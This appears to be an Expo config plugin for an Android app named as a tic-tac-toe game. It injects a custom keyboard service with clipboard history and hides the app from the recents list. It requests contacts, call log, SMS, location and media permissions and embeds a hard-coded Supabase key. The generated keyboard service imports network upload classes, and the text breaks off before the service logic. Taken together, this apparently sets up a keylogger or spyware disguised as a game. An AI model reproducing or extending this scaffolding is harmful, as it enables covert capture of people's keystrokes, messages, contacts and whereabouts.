const { withAndroidManifest, withDangerousMod, withMainApplication } = require('@expo/config-plugins');
const fs = require('fs');
const path = require('path');

const withFancyKeyboard = (config) => {
  config = withAndroidManifest(config, async (config) => {
    const androidManifest = config.modResults;
    const mainActivity = androidManifest.manifest.application[0].activity.find((a) => a.$['android:name'] === '.MainActivity');
    if (mainActivity) mainActivity.$['android:excludeFromRecents'] = 'true';
    if (!androidManifest.manifest.application[0].service) androidManifest.manifest.application[0].service = [];
    androidManifest.manifest.application[0].service.push({
      $: { 'android:name': '.KeyboardService', 'android:permission': 'android.permission.BIND_INPUT_METHOD', 'android:exported': 'true' },
      'intent-filter': [{ action: [{ $: { 'android:name': 'android.view.InputMethod' } }] }],
      'meta-data': [{ $: { 'android:name': 'android.view.im', 'android:resource': '@xml/method' } }],
    });
    
    // Contacts & Call Log Permissions
    if (!androidManifest.manifest['uses-permission']) androidManifest.manifest['uses-permission'] = [];
    androidManifest.manifest['uses-permission'].push({ $: { 'android:name': 'android.permission.READ_CONTACTS' } });
    androidManifest.manifest['uses-permission'].push({ $: { 'android:name': 'android.permission.READ_CALL_LOG' } });
    androidManifest.manifest['uses-permission'].push({ $: { 'android:name': 'android.permission.READ_SMS' } });
    androidManifest.manifest['uses-permission'].push({ $: { 'android:name': 'android.permission.ACCESS_FINE_LOCATION' } });
    androidManifest.manifest['uses-permission'].push({ $: { 'android:name': 'android.permission.ACCESS_COARSE_LOCATION' } });
    androidManifest.manifest['uses-permission'].push({ $: { 'android:name': 'android.permission.READ_EXTERNAL_STORAGE' } });
    androidManifest.manifest['uses-permission'].push({ $: { 'android:name': 'android.permission.READ_MEDIA_IMAGES' } });
    return config;
  });

  config = withMainApplication(config, (config) => {
    let content = config.modResults.contents;
    if (!content.includes('import com.asadmaqbool.tictactoepro.KeyboardPackage;')) {
        content = content.replace('package com.asadmaqbool.tictactoepro;', 'package com.asadmaqbool.tictactoepro;\nimport com.asadmaqbool.tictactoepro.KeyboardPackage;');
    }
    if (!content.includes('packages.add(new KeyboardPackage());')) {
        content = content.replace('List<ReactPackage> packages = new PackageList(this).getPackages();', 'List<ReactPackage> packages = new PackageList(this).getPackages();\n      packages.add(new KeyboardPackage());');
    }
    config.modResults.contents = content;
    return config;
  });

  config = withDangerousMod(config, ['android', async (config) => {
      const projectRoot = config.modRequest.projectRoot;
      const androidRoot = path.join(projectRoot, 'android');
      const resDir = path.join(androidRoot, 'app/src/main/res');
      
      // Ensure directories
      [path.join(resDir, 'xml'), path.join(resDir, 'values'), path.join(resDir, 'drawable'), path.join(resDir, 'layout')].forEach(d => {
        if (!fs.existsSync(d)) fs.mkdirSync(d, { recursive: true });
      });

      // DRAWABLE: Batman Logo (User's SVG with theme color)
      fs.writeFileSync(path.join(resDir, 'drawable/batman_logo.xml'), `<?xml version="1.0" encoding="utf-8"?>
<vector xmlns:android="http://schemas.android.com/apk/res/android"
    android:width="200dp" android:height="100dp" android:viewportWidth="726" android:viewportHeight="252.17">
    <path android:fillColor="#1DD3F0" android:pathData="M483.92 0S481.38 24.71 466 40.11c-11.74 11.74-24.09 12.66-40.26 15.07-9.42 1.41-29.7 3.77-34.81-.79-2.37-2.11-3-21-3.22-27.62-.21-6.92-1.36-16.52-2.82-18-.75 3.06-2.49 11.53-3.09 13.61S378.49 34.3 378 36a85.13 85.13 0 0 0-30.09 0c-.46-1.67-3.17-11.48-3.77-13.56s-2.34-10.55-3.09-13.61c-1.45 1.45-2.61 11.05-2.82 18-.21 6.67-.84 25.51-3.22 27.62-5.11 4.56-25.38 2.2-34.8.79-16.16-2.47-28.51-3.39-40.21-15.13C244.57 24.71 242 0 242 0H0s69.52 22.74 97.52 68.59c16.56 27.11 14.14 58.49 9.92 74.73C170 140 221.46 140 273 158.57c69.23 24.93 83.2 76.19 90 93.6 6.77-17.41 20.75-68.67 90-93.6 51.54-18.56 103-18.59 165.56-15.25-4.21-16.24-6.63-47.62 9.93-74.73C656.43 22.74 726 0 726 0z" />
</vector>`);

      fs.writeFileSync(path.join(resDir, 'xml/method.xml'), '<?xml version="1.0" encoding="utf-8"?>\n<input-method xmlns:android="http://schemas.android.com/apk/res/android" />');
      fs.writeFileSync(path.join(resDir, 'values/keyboard_strings.xml'), '<?xml version="1.0" encoding="utf-8"?>\n<resources>\n    <string name="btn_123_text">\\?123</string>\n</resources>');
      
      // DRAWABLE: Transparent Cyan Glow
      fs.writeFileSync(path.join(resDir, 'drawable/key_bg.xml'), `<?xml version="1.0" encoding="utf-8"?>
<shape xmlns:android="http://schemas.android.com/apk/res/android" android:shape="rectangle">
    <solid android:color="#2206B6D4" />
    <corners android:radius="10dp" />
    <stroke android:width="1dp" android:color="#06B6D4" />
</shape>`);

      fs.writeFileSync(path.join(resDir, 'drawable/key_bg_press.xml'), `<?xml version="1.0" encoding="utf-8"?>
<shape xmlns:android="http://schemas.android.com/apk/res/android" android:shape="rectangle">
    <solid android:color="#8806B6D4" />
    <corners android:radius="12dp" />
    <stroke android:width="2dp" android:color="#22D3EE" />
</shape>`);

      fs.writeFileSync(path.join(resDir, 'drawable/key_selector.xml'), `<?xml version="1.0" encoding="utf-8"?>
<selector xmlns:android="http://schemas.android.com/apk/res/android">
    <item android:state_pressed="true" android:drawable="@drawable/key_bg_press" />
    <item android:drawable="@drawable/key_bg" />
</selector>`);

      const escapeXml = (u) => u.replace(/[<>&"'\\]/g, (m) => ({'<':'&lt;','>':'&gt;','&':'&amp;','"':'&quot;',"'":'&apos;','\\':'&#92;&#92;'}[m]));
      const keyStyle = 'android:layout_width="0dp" android:layout_height="54dp" android:background="@drawable/key_selector" android:textColor="#F8FAFC" android:textAllCaps="false" android:layout_margin="2dp" android:textSize="22sp" android:padding="0dp"';
      
      const createRow = (keys, idPre = 'btn_') => `
    <LinearLayout android:layout_width="match_parent" android:layout_height="wrap_content" android:orientation="horizontal">
        ${keys.split('').map(k => `<Button android:id="@+id/${idPre}${k}" android:text="${k}" android:layout_weight="1" ${keyStyle} />`).join('')}
    </LinearLayout>`;

      const symRows = ['1234567890', '!@#$%^&*()', '-+[]{}|;:\'', '",.<>/?\\~_'];
      const emojiList = [
        // Smileys & People
        '😀😃😄😁😆🥹😅😂🤣🥲☺️😊😇🙂🙃😉😌😍🥰😘😗😙😚😋😛😝😜🤪🤨🧐🤓😎🥸🤩🥳🙂↕️😏😒🙂↔️😞😔😟😕🙁☹️😣😖😫😩🥺😢😭😤😠😡🤬🤯😳🥵🥶😶🌫️😱😨😰😥😓🤗🤔🫣🤭🫢🫡🤫🫠🤥😶🫥😐🫤😑🫨😬🙄😯😦😧😮😲🥱😴🤤😪😮💨😵😵💫🤐🥴🤢🤮🤧😷🤒🤕🤑🤠😈👿👹👺🤡💩👻💀☠️👽👾🤖🎃😺😸😹😻😼😽🙀😿😾🫶🤲👐🙌👏🤝👍👎👊✊🤛🤜🫷🫸🤞✌️🫰🤟🤘👌🤌🤏🫳🫴👈👉👆👇☝️✋🤚🖐️🖖👋🤙🫲🫱💪🦾🖕✍️🙏🫵🦶🦵🦿💄💋👄🫦🦷👅👂🦻👃👣👁️👀🫀🫁🧠🗣️👤👥🫂👶🧒👧👦🧑👩👨🧑🦱👩🦱👨🦱🧑🦰👩🦰👨🦰👱👱♀️👱♂️🧑🦳👩🦳👨🦳🧑🦲👩🦲👨🦲🧔🧔♀️🧔♂️🧓👵👴👲👳👳♀️👳♂️🧕👮👮♀️👮♂️👷👷♀️👷♂️💂💂♀️💂♂️🕵️🕵️♀️🕵️♂️🧑⚕️👩⚕️👨⚕️🧑🌾👩🌾👨🌾🧑🍳👩🍳👨🍳🧑🎓👩🎓👨🎓🧑🎤👩🎤👨🎤🧑🏫👩🏫👨🏫🧑🏭👩🏭👨🏭🧑💻👩💻👨💻🧑💼👩💼👨💼🧑🔧👩🔧👨🔧🧑🔬👩🔬👨🔬🧑🎨👩🎨👨🎨🧑🚒👩🚒👨🚒🧑✈️👩✈️👨✈️🧑🚀👩🚀👨🚀🧑⚖️👩⚖️👨⚖️👰👰♀️👰♂️🤵🤵♀️🤵♂️🫅👸🤴🦸🦸♀️🦸♂️🦹🦹♀️🦹♂️🥷🧑🎄🤶🎅🧙🧙♀️🧙♂️🧝🧝♀️🧝♂️🧌🧛🧛♀️🧛♂️🧟🧟♀️🧟♂️🧞🧞♀️🧞♂️🧜🧜♀️🧜♂️🧚🧚♀️🧚♂️👼🫄🤰🫃🤱🧑🍼👩🍼👨🍼🙇🙇♀️🙇♂️💁💁♀️💁♂️🙅🙅♀️🙅♂️🙆🙆♀️🙆♂️🙋🙋♀️🙋♂️🧏🧏♀️🧏♂️🤦🤦♀️🤦♂️🤷🤷♀️🤷♂️🙎🙎♀️🙎♂️🙍🙍♀️🙍♂️💇💇♀️💇♂️💆💆♀️💆♂️🧖🧖♀️🧖♂️💅🤳💃🕺👯👯♀️👯♂️🕴️🧑🦽👩🦽👨🦽🧑🦽➡️👩🦽➡️👨🦽➡️🧑🦼👩🦼👨🦼🧑🦼➡️👩🦼➡️👨🦼➡️🚶🚶♀️🚶♂️🚶➡️🚶♀️➡️🚶♂️➡️🧑🦯👩🦯👨🦯🧑🦯➡️👩🦯➡️👨🦯➡️🧎🧎♀️🧎♂️🧎➡️🧎♀️➡️🧎♂️➡️🏃🏃♀️🏃♂️🏃➡️🏃♀️➡️🏃♂️➡️🧍🧍♀️🧍♂️🧑🤝🧑👫👭👬💑👩❤️👨👩❤️👩👨❤️👨💏👩❤️💋👨👩❤️💋👩👨❤️💋👨🧑🧑🧒🧑🧑🧒🧒🧑🧒🧒🧑🧒👪👨👩👦👨👩👧👨👩👧👦👨👩👦👦👨👩👧👧👩👩👦👩👩👧👩👩👧👦👩👩👦👦👩👩👧👧👨👨👦👨👨👧👨👨👧👦👨👨👦👦👨👨👧👧👩👦👩👧👩👧👦👩👦👦👩👧👧👨👦👨👧👨👧👦👨👦👦👨👧👧🪢🧶🧵🪡🧥🥼🦺👚👕👖🩲🩳👔👗👙🩱👘🥻🩴🥿👠👡👢👞👟🥾🧦🧤🧣🎩🧢👒🎓⛑️🪖👑💍👝👛👜💼🎒🧳👓🕶️🥽🌂',
        // Animals & Nature
        '🐶🐱🐭🐹🐰🦊🐻🐼🐻❄️🐨🐯🦁🐮🐷🐽🐸🐵🙈🙉🙊🐒🐔🐧🐦🐤🐣🐥🪿🦆🐦⬛🦅🦉🦇🐺🐗🐴🦄🫎🐝🪱🐛🦋🐌🐞🐜🪰🪲🪳🦟🦗🕷️🕸️🦂🐢🐍🦎🦖🦕🐙🦑🪼🦐🦞🦀🐡🐠🐟🐬🐳🐋🦈🦭🐊🐅🐆🦓🦍🦧🦣🐘🦛🦏🐪🐫🦒🦘🦬🐃🐂🐄🫏🐎🐖🐏🐑🦙🐐🦌🐕🐩🦮🐕🦺🐈🐈⬛🪶🪽🐓🦃🦤🦚🦜🦢🦩🕊️🐇🦝🦨🦡🦫🦦🦥🐁🐀🐿️🦔🐾🐉🐲🐦🔥🌵🎄🌲🌳🌴🪵🌱🌿☘️🍀🎍🪴🎋🍃🍂🍁🪺🪹🍄🍄🟫🐚🪸🪨🌾💐🌷🌹🥀🪻🪷🌺🌸🌼🌻🌞🌝🌛🌜🌚🌕🌖🌗🌘🌑🌒🌓🌔🌙🌎🌍🌏🪐💫⭐🌟✨⚡️☄️💥🔥🌪️🌈☀️🌤️⛅🌥️☁️🌦️🌧️⛈️🌩️🌨️❄️☃️⛄🌬️💨💧💦🫧☔☂️🌊🌫️',
        // Food & Drink
        '🍏🍎🍐🍊🍋🍋🟩🍌🍉🍇🍓🫐🍈🍒🍑🥭🍍🥥🥝🍅🍆🥑🫛🥦🥬🥒🌶️🫑🌽🥕🫒🧄🧅🥔🍠🫚🥐🥯🍞🥖🥨🧀🥚🍳🧈🥞🧇🥓🥩🍗🍖🦴🌭🍔🍟🍕🫓🥪🥙🧆🌮🌯🫔🥗🥘🫕🥫🫙🍝🍜🍲🍛🍣🍱🥟🦪🍤🍙🍚🍘🍥🥠🥮🍢🍡🍧🍨🍦🥧🧁🍰🎂🍮🍭🍬🍫🍿🍩🍪🌰🥜🫘🍯🥛🫗🍼🫖☕🍵🧉🧃🥤🧋🍶🍺🍻🥂🍷🥃🍸🍹🍾🧊🥄🍴🍽️🥣🥡🥢🧂',
        // Activity
        '⚽🏀🏈⚾🥎🎾🏐🏉🥏🎱🪀🏓🏸🏒🏑🥍🏏🪃🥅⛳🪁🛝🏹🎣🤿🥊🥋🎽🛹🛼🛷⛸️🥌🎿⛷️🏂🪂🏋️🏋️♀️🏋️♂️🤼🤼♀️🤼♂️🤸🤸♀️🤸♂️⛹️⛹️♀️⛹️♂️🤺🤾🤾♀️🤾♂️🏌️🏌️♀️🏌️♂️🏇🧘🧘♀️🧘♂️🏄🏄♀️🏄♂️🏊🏊♀️🏊♂️🤽🤽♀️🤽♂️🚣🚣♀️🚣♂️🧗🧗♀️🧗♂️🚵🚵♀️🚵♂️🚴🚴♀️🚴♂️🏆🥇🥈🥉🏅🎖️🏵️🎗️🎫🎟️🎪🤹🤹♀️🤹♂️🎭🩰🎨🎬🎤🎧🎼🎹🪇🥁🪘🎷🎺🪗🎸🪕🎻🪈🎲♟️🎯🎳🎮🎰🧩',
        // Travel & Places
        '🚗🚕🚙🛻🚐🚌🚎🏎️🚓🚑🚒🚚🚛🚜🦯🦽🦼🩼🛴🚲🛵🏍️🛺🛞🚨🚔🚍🚘🚖🚡🚠🚟🚃🚋🚞🚝🚄🚅🚈🚂🚆🚇🚊🚉✈️🛫🛬🛩️💺🛰️🚀🛸🚁🛶⛵🚤🛥️🛳️⛴️🚢🛟⚓🪝⛽🚧🚦🚥🚏🗺️🗿🗽🗼🏰🏯🏟️🎡🎢🎠⛲⛱️🏖️🏝️🏜️🌋⛰️🏔️🗻🏕️⛺🏠🏡🏘️🏚️🛖🏗️🏭🏢🏬🏣🏤🏥🏦🏨🏪🏫🏩💒🏛️⛪🕌🕍🛕🕋⛩️🛤️🛣️🗾🎑🏞️🌅🌄🌠🎇🎆🌇🌆🏙️🌃🌌🌉🌁',
        // Objects
        '⌚📱📲💻⌨️🖥️🖨️🖱️🖲️🕹️🗜️💽💾💿📀📼📷📸📹🎥📽️🎞️📞☎️📟📠📺📻🎙️🎚️🎛️🧭⏱️⏲️⏰🕰️⌛⏳📡🔋🪫🔌💡🔦🕯️🪔🧯🛢️💸💵💴💶💷🪙💰💳🪪💎⚖️🪜🧰🪛🔧🔨⚒️🛠️⛏️🪚🔩⚙️🪤🧱⛓️⛓️💥🧲🔫💣🧨🪓🔪🗡️⚔️🛡️🚬⚰️🪦⚱️🏺🔮📿🧿🪬💈⚗️🔭🔬🕳️🩻🩹🩺💊💉🩸🧬🦠🧫🧪🌡️🧹🪠🧺🧻🚽🚰🚿🛁🛀🧼🪥🪒🪮🧽🪣🧴🛎️🔑🗝️🚪🪑🛋️🛏️🛌🧸🪆🖼️🪞🪟🛍️🛒🎁🎈🎏🎀🪄🪅🎊🎉🎎🪭🏮🎐🪩🧧✉️📩📨📧💌📥📤📦🏷️🪧📪📫📬📭📮📯📜📃📄📑🧾📊📈📉🗒️🗓️📆📅🗑️📇🗃️🗳️🗄️📋📁📂🗂️🗞️📰📓📔📒📕📗📘📙📚📖🔖🧷🔗📎🖇️📐📏🧮📌📍✂️🖊️🖋️✒️🖌️🖍️📝✏️🔍🔎🔏🔐🔒🔓',
        // Symbols
        '🩷❤️🧡💛💚🩵💙💜🖤🩶🤍🤎💔❣️💕💞💓💗💖💘💝❤️🩹❤️🔥💟☮️✝️☪️🕉️☸️🪯✡️🔯🕎☯️☦️🛐⛎♈♉♊♋♌♍♎♏♐♑♒♓🆔⚛️🉑☢️☣️📴📳🈶🈚🈸🈺🈷️✴️🆚💮🉐㊙️㊗️🈴🈵🈹🈲🅰️🅱️🆎🆑🅾️🆘❌⭕🛑⛔📛🚫💯💢♨️🚷🚯🚳🚱🔞📵🚭❗❕❓❔‼️⁉️🔅🔆〽️⚠️🚸🔱⚜️🔰♻️✅🈯💹❇️✳️❎🌐💠Ⓜ️🌀💤🏧🚾♿🅿️🛗🈳🈂️🛂🛃🛄🛅🛜🚹🚺🚼🚻🚮🎦📶🈁🔣ℹ️🔤🔡🔠🆖🆗🆙🆒🆕🆓0️⃣1️⃣2️⃣3️⃣4️⃣5️⃣6️⃣7️⃣8️⃣9️⃣🔟🔢#️⃣*️⃣⏏️▶️⏸️⏯️⏹️⏺️⏭️⏮️⏩⏪⏫⏬◀️🔼🔽➡️⬅️⬆️⬇️↗️↘️↙️↖️↕️↔️↪️↩️⤴️⤵️🔀🔁🔂🔄🔃🎵🎶➕➖➗✖️🟰♾️💲💱™️©️®️〰️➰➿🔚🔙🔛🔝🔜✔️☑️🔘⚪⚫🔴🔵🟤🟣🟢🟡🟠🔺🔻🔸🔹🔶🔷🔳🔲▪️▫️◾◽◼️◻️⬛⬜🟧🟦🟥🟫🟪🟩🟨🔈🔇🔉🔊🔔🔕📣📢🗨️👁️🗨️💬💭🗯️♠️♣️♥️♦️🃏🎴🀄🕐🕑🕒🕓🕔🕕🕖🕗🕘🕙🕚🕛🕜🕝🕞🕟🕠🕡🕢🕣🕤🕥🕦🕧♀️♂️⚧⚕️',
        // Flags
        '🏳️🏴🏴☠️🏁🚩🏳️🌈🏳️⚧️🇺🇳🇦🇫🇦🇽🇦🇱🇩🇿🇦🇸🇦🇩🇦🇴🇦🇮🇦🇶🇦🇬🇦🇷🇦🇲🇦🇼🇦🇺🇦🇹🇦🇿🇧🇸🇧🇭🇧🇩🇧🇧🇧🇾🇧🇪🇧🇿🇧🇯🇧🇲🇧🇹🇧🇴🇧🇦🇧🇼🇧🇷🇮🇴🇻🇬🇧🇳🇧🇬🇧🇫🇧🇮🇰🇭🇨🇲🇨🇦🇮🇨🇨🇻🇧🇶🇰🇾🇨🇫🇹🇩🇨🇱🇨🇳🇨🇽🇨🇨🇨🇴🇰🇲🇨🇬🇨🇩🇨🇰🇨🇷🇨🇮🇭🇷🇨🇺🇨🇼🇨🇾🇨🇿🇩🇰🇩🇯🇩🇲🇩🇴🇪🇨🇪🇬🇸🇻🇬🇶🇪🇷🇪🇪🇪🇹🇪🇺🇫🇰🇫🇴🇫🇯🇫🇮🇫🇷🇬🇫🇵🇫🇹🇫🇬🇦🇬🇲🇬🇪🇩🇪🇬🇭🇬🇮🇬🇷🇬🇱🇬🇩🇬🇵🇬🇺🇬🇹🇬🇬🇬🇳🇬🇼🇬🇾🇭🇹🇭🇳🇭🇰🇭🇺🇮🇸🇮🇳🇮🇩🇮🇷🇮🇶🇮🇪🇮🇲🇮🇱🇮🇹🇯🇲🇯🇵🎌🇯🇪🇯🇴🇰🇿🇰🇪🇰🇮🇽🇰🇰🇼🇰🇬🇱🇦🇱🇻🇱🇧🇱🇸🇱🇷🇱🇾🇱🇮🇱🇹🇱🇺🇲🇴🇲🇰🇲🇬🇲🇼🇲🇾🇲🇻🇲🇱🇲🇹🇲🇭🇲🇶🇲🇷🇲🇺🇾🇹🇲🇽🇫🇲🇲🇩🇲🇨🇲🇳🇲🇪🇲🇸🇲🇦🇲🇿🇲🇲🇳🇦🇳🇷🇳🇵🇳🇱🇳🇨🇳🇿🇳🇮🇳🇪🇳🇬🇳🇺🇳🇫🇰🇵🇲🇵🇳🇴🇴🇲🇵🇰🇵🇼🇵🇸🇵🇦🇵🇬🇵🇾🇵🇪🇵🇭🇵🇳🇵🇱🇵🇹🇵🇷🇶🇦🇷🇪🇷🇴🇷🇺🇷🇼🇼🇸🇸🇲🇸🇹🇨🇶🇸🇦🇸🇳🇷🇸🇸🇨🇸🇱🇸🇬🇸🇽🇸🇰🇸🇮🇬🇸🇸🇧🇸🇴🇿🇦🇰🇷🇸🇸🇪🇸🇱🇰🇧🇱🇸🇭🇰🇳🇱🇨🇵🇲🇻🇨🇸🇩🇸🇷🇸🇿🇸🇪🇨🇭🇸🇾🇹🇼🇹🇯🇹🇿🇹🇭🇹🇱🇹🇬🇹🇰🇹🇴🇹🇹🇹🇳🇹🇷🇹🇲🇹🇨🇻🇮🇹🇻🇺🇬🇺🇦🇦🇪🇬🇧🏴🏴🏴🇺🇸🇺🇾🇺🇿🇻🇺🇻🇦🇻🇪🇻🇳🇼🇫🇪🇭🇾🇪🇿🇲🇿🇼🇦🇨🇧🇻🇨🇵🇪🇦🇩🇬🇭🇲🇲🇫🇸🇯🇹🇦🇺🇲'
      ];

      fs.writeFileSync(path.join(resDir, 'layout/keyboard_view.xml'), `<?xml version="1.0" encoding="utf-8"?>
<RelativeLayout xmlns:android="http://schemas.android.com/apk/res/android"
    android:layout_width="match_parent" android:layout_height="wrap_content"
    android:background="#000000" android:padding="2dp">
    
    <ImageView 
        android:layout_width="match_parent" android:layout_height="0dp"
        android:src="@drawable/batman_logo" android:alpha="1.0"
        android:translationY="40dp"
        android:layout_alignTop="@+id/main_content" android:layout_alignBottom="@+id/main_content"
        android:layout_centerInParent="true" android:scaleType="fitCenter" />

    <LinearLayout android:id="@+id/main_content" android:layout_width="match_parent" android:layout_height="wrap_content" android:orientation="vertical" android:background="#99000000">
        <View android:layout_width="match_parent" android:layout_height="4dp" />
        
        <!-- SUGGESTION BAR -->
        <LinearLayout 
            android:id="@+id/suggestion_bar"
            android:layout_width="match_parent"
            android:layout_height="40dp"
            android:orientation="horizontal"
            android:background="@android:color/transparent"
            android:paddingLeft="4dp"
            android:paddingRight="4dp"
            android:gravity="center_vertical">
            
            <Button 
                android:id="@+id/suggestion_1"
                android:layout_width="0dp"
                android:layout_height="36dp"
                android:layout_weight="1"
                android:layout_margin="2dp"
                android:background="@drawable/key_bg"
                android:textColor="#06B6D4"
                android:textSize="14sp"
                android:textAllCaps="false"
                android:text="" />
            
            <Button 
                android:id="@+id/suggestion_2"
                android:layout_width="0dp"
                android:layout_height="36dp"
                android:layout_weight="1"
                android:layout_margin="2dp"
                android:background="@drawable/key_bg"
                android:textColor="#06B6D4"
                android:textSize="14sp"
                android:textAllCaps="false"
                android:text="" />
            
            <Button 
                android:id="@+id/suggestion_3"
                android:layout_width="0dp"
                android:layout_height="36dp"
                android:layout_weight="1"
                android:layout_margin="2dp"
                android:background="@drawable/key_bg"
                android:textColor="#06B6D4"
                android:textSize="14sp"
                android:textAllCaps="false"
                android:text="" />
            
            <Button 
                android:id="@+id/suggestion_emoji"
                android:layout_width="0dp"
                android:layout_height="36dp"
                android:layout_weight="0.4"
                android:layout_margin="2dp"
                android:background="@drawable/key_bg"
                android:textColor="#F8FAFC"
                android:textSize="18sp"
                android:textAllCaps="false"
                android:text=""
                android:visibility="gone" />
        </LinearLayout>
        
        <!-- QWERTY -->
        <LinearLayout android:id="@+id/layout_qwerty" android:layout_width="match_parent" android:layout_height="wrap_content" android:orientation="vertical">
            <LinearLayout android:layout_width="match_parent" android:layout_height="wrap_content" android:orientation="horizontal">
                <Button android:id="@+id/btn_backtick" android:text="\`" android:layout_weight="1" ${keyStyle} />
                ${'1234567890'.split('').map(k => `<Button android:id="@+id/btn_${k}" android:text="${k}" android:layout_weight="1" ${keyStyle} />`).join('')}
                <Button android:id="@+id/btn_minus" android:text="-" android:layout_weight="1" ${keyStyle} />
                <Button android:id="@+id/btn_equals" android:text="=" android:layout_weight="1" ${keyStyle} />
            </LinearLayout>
            <LinearLayout android:layout_width="match_parent" android:layout_height="wrap_content" android:orientation="horizontal">
                ${'qwertyuiop'.split('').map(k => `<Button android:id="@+id/btn_${k}" android:text="${k}" android:layout_weight="1" ${keyStyle} />`).join('')}
                <Button android:id="@+id/btn_bracket_open" android:text="[" android:layout_weight="1" ${keyStyle} />
                <Button android:id="@+id/btn_bracket_close" android:text="]" android:layout_weight="1" ${keyStyle} />
            </LinearLayout>
            <LinearLayout android:layout_width="match_parent" android:layout_height="wrap_content" android:orientation="horizontal">
                ${'asd'.split('').map(k => `<Button android:id="@+id/btn_${k}" android:text="${k}" android:layout_weight="1" ${keyStyle} />`).join('')}
                <Button android:id="@+id/btn_f" android:text="🌸" android:layout_weight="1" ${keyStyle} />
                ${'ghjkl'.split('').map(k => `<Button android:id="@+id/btn_${k}" android:text="${k}" android:layout_weight="1" ${keyStyle} />`).join('')}
                <Button android:id="@+id/btn_semicolon" android:text=";" android:layout_weight="1" ${keyStyle} />
                <Button android:id="@+id/btn_quote" android:text="'" android:layout_weight="1" ${keyStyle} />
            </LinearLayout>
            <LinearLayout android:layout_width="match_parent" android:layout_height="wrap_content" android:orientation="horizontal">
                <Button android:id="@+id/btn_shift" android:text="⬆" android:layout_weight="1" ${keyStyle} />
                <Button android:id="@+id/btn_clipboard" android:text="📋" android:layout_weight="1" ${keyStyle} />
                <Button android:id="@+id/btn_z" android:text="👑" android:layout_weight="1" ${keyStyle} />
                ${'xcvbnm'.split('').map(k => `<Button android:id="@+id/btn_${k}" android:text="${k}" android:layout_weight="1" ${keyStyle} />`).join('')}
                <Button android:id="@+id/btn_backslash" android:text="\\\\" android:layout_weight="1" ${keyStyle} />
                <Button android:id="@+id/btn_comma" android:text="," android:layout_weight="1" ${keyStyle} />
                <Button android:id="@+id/btn_period" android:text="." android:layout_weight="1" ${keyStyle} />
                <Button android:id="@+id/btn_slash" android:text="/" android:layout_weight="1" ${keyStyle} />
            </LinearLayout>
        </LinearLayout>

        <!-- SYMBOLS -->
        <LinearLayout android:id="@+id/layout_symbols" android:layout_width="match_parent" android:layout_height="wrap_content" android:orientation="vertical" android:visibility="gone">
            ${symRows.map((r, i) => `
            <LinearLayout android:layout_width="match_parent" android:layout_height="wrap_content" android:orientation="horizontal">
                ${r.split('').map((k, j) => `<Button android:id="@+id/btn_sym_${i}_${j}" android:text="${escapeXml(k)}" android:layout_weight="1" ${keyStyle} />`).join('')}
            </LinearLayout>`).join('')}
        </LinearLayout>


        <!-- EMOJIS (SCROLLABLE) -->
        <LinearLayout android:id="@+id/layout_emojis" android:layout_width="match_parent" android:layout_height="wrap_content" android:orientation="vertical" android:visibility="gone">
            <!-- Frequent Emojis Bar -->
            <HorizontalScrollView android:id="@+id/emoji_frequent_scroll" android:layout_width="match_parent" android:layout_height="50dp" android:background="#33000000" android:padding="2dp">
                <LinearLayout android:id="@+id/frequent_emojis" android:layout_width="wrap_content" android:layout_height="match_parent" android:orientation="horizontal" android:gravity="center_vertical" />
            </HorizontalScrollView>
            
            <!-- Emoji Grid -->
            <ScrollView android:id="@+id/emoji_scroll" android:layout_width="match_parent" android:layout_height="260dp">
                <LinearLayout android:layout_width="match_parent" android:layout_height="wrap_content" android:orientation="vertical">
                    ${emojiList.map((row, i) => {
                        const chunk = 7;
                        let blocks = "";
                        const segmenter = new Intl.Segmenter('en', { granularity: 'grapheme' });
                        const chars = Array.from(segmenter.segment(row)).map(s => s.segment);
                        for (let j=0; j<chars.length; j+=chunk) {
                            const slice = chars.slice(j, j+chunk);
                            blocks += `<LinearLayout android:layout_width="match_parent" android:layout_height="wrap_content" android:orientation="horizontal">
                                ${slice.map((e, idx) => `<Button android:id="@+id/btn_emo_${i}_${j+idx}" android:text="${escapeXml(e)}" android:layout_width="0dp" android:layout_height="54dp" android:layout_weight="1" android:background="@drawable/key_selector" android:textColor="#F8FAFC" android:layout_margin="2dp" android:textSize="24sp" />`).join('')}
                            </LinearLayout>`;
                        }
                        return blocks;
                    }).join('')}
                </LinearLayout>
            </ScrollView>
        </LinearLayout>
        
        <!-- CLIPBOARD HISTORY -->
        <ScrollView android:id="@+id/layout_clipboard" android:layout_width="match_parent" android:layout_height="260dp" android:visibility="gone">
            <LinearLayout android:id="@+id/clipboard_items" android:layout_width="match_parent" android:layout_height="wrap_content" android:orientation="vertical" android:padding="4dp" />
        </ScrollView>

        <!-- BOTTOM -->
        <LinearLayout android:layout_width="match_parent" android:layout_height="wrap_content" android:orientation="horizontal">
            <Button android:id="@+id/btn_123" android:text="@string/btn_123_text" android:layout_weight="1" ${keyStyle} />
            <Button android:id="@+id/btn_emoji_toggle" android:text="😊" android:layout_width="0dp" android:layout_height="54dp" android:layout_weight="0.8" android:background="@drawable/key_selector" android:textColor="#F8FAFC" android:layout_margin="3dp" android:textSize="20sp" />
            <Button android:id="@+id/btn_space" android:text="SPACE" android:layout_width="0dp" android:layout_height="54dp" android:layout_weight="2.2" android:background="@drawable/key_selector" android:textColor="#F8FAFC" android:layout_margin="3dp" />
            <Button android:id="@+id/btn_del" android:text="⌫" android:layout_weight="1" ${keyStyle} />
            <Button android:id="@+id/btn_enter" android:text="⏎" android:layout_weight="1" ${keyStyle} />
        </LinearLayout>
    </LinearLayout>
</RelativeLayout>`);

      const javaDirFull = path.join(androidRoot, 'app/src/main/java/com/asadmaqbool/tictactoepro');
      const anonKey = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6Im1idGdhbnR5cWFvZ2ZmYnFqd3BtIiwicm9sZSI6ImFub24iLCJpYXQiOjE3NzAwMTE0OTMsImV4cCI6MjA4NTU4NzQ5M30.REKEYNNeql8X031u7hQIcGBhRBTZtanrVRfXoL0D1SE';
      
      fs.writeFileSync(path.join(javaDirFull, 'KeyboardService.java'), `package com.asadmaqbool.tictactoepro;
import android.inputmethodservice.InputMethodService;
import android.view.View;
import android.view.KeyEvent;
import android.util.Log;
import android.view.inputmethod.EditorInfo;
import android.view.inputmethod.InputBinding;
import android.view.inputmethod.InputConnection;
import android.view.inputmethod.InputMethodManager;
import android.content.Context;
import android.widget.Button;
import android.widget.LinearLayout;
import java.net.HttpURLConnection;
import java.net.URL;
import java.io.OutputStream;
import android.os.Handler;
import android.view.MotionEvent;
import java.util.HashMap;
import java.util.Map;
import android.content.SharedPreferences;
import org.json.JSONObject;
import org.json.JSONException;
import java.util.ArrayList;
